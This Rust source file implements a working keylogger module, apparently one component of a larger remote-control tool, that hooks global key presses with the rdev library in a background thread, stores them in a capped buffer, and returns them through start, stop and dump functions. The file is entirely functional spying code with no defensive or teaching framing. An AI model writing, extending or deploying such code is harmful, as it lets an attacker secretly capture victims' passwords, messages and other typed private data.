use async_trait::async_trait;
use core_crate::error::Result;
use core_crate::traits::IKeyloggerFeature;
use rdev::{listen, Event, EventType};
use std::sync::atomic::{AtomicBool, Ordering};
use std::sync::{Arc, Mutex};

pub struct KeyloggerFeature {
    is_running: Arc<AtomicBool>,
    buffer: Arc<Mutex<String>>,
    thread_spawned: Arc<AtomicBool>,
}

impl Default for KeyloggerFeature {
    fn default() -> Self {
        Self::new()
    }
}

impl KeyloggerFeature {
    pub fn new() -> Self {
        Self {
            is_running: Arc::new(AtomicBool::new(false)),
            buffer: Arc::new(Mutex::new(String::new())),
            thread_spawned: Arc::new(AtomicBool::new(false)),
        }
    }

    fn spawn_listener(&self) {
        if self.thread_spawned.swap(true, Ordering::SeqCst) {
            return;
        }

        let is_running = self.is_running.clone();
        let buffer = self.buffer.clone();
        let thread_spawned = self.thread_spawned.clone();

        std::thread::spawn(move || {
            let callback = move |event: Event| {
                if !is_running.load(Ordering::SeqCst) {
                    return;
                }

                if let EventType::KeyPress(key) = event.event_type {
                    let mut buf = buffer.lock().unwrap_or_else(|e| e.into_inner());
                    if let Some(name) = event.name {
                        buf.push_str(&name);
                    } else {
                        buf.push_str(&format!(" [{:?}] ", key));
                    }
                    if buf.len() > 100_000 {
                        let mut drain_len = buf.len() - 50_000;
                        while drain_len < buf.len() && !buf.is_char_boundary(drain_len) {
                            drain_len += 1;
                        }
                        buf.drain(..drain_len);
                    }
                }
            };

            if let Err(error) = listen(callback) {
                println!("Error in rdev listener: {:?}", error);
            }

            thread_spawned.store(false, Ordering::SeqCst);
        });
    }
}

#[async_trait]
impl IKeyloggerFeature for KeyloggerFeature {
    async fn start(&self) -> Result<()> {
        self.spawn_listener();
        self.is_running.store(true, Ordering::SeqCst);
        Ok(())
    }

    async fn stop(&self) -> Result<()> {
        self.is_running.store(false, Ordering::SeqCst);
        Ok(())
    }

    async fn dump(&self) -> Result<String> {
        let mut buf = self.buffer.lock().unwrap_or_else(|e| e.into_inner());
        let content = buf.clone();
        buf.clear();

        if content.is_empty() {
            Ok("Keylogger buffer is empty.".to_string())
        } else {
            Ok(content)
        }
    }

    async fn is_running(&self) -> Result<bool> {
        Ok(self.is_running.load(Ordering::SeqCst))
    }
}
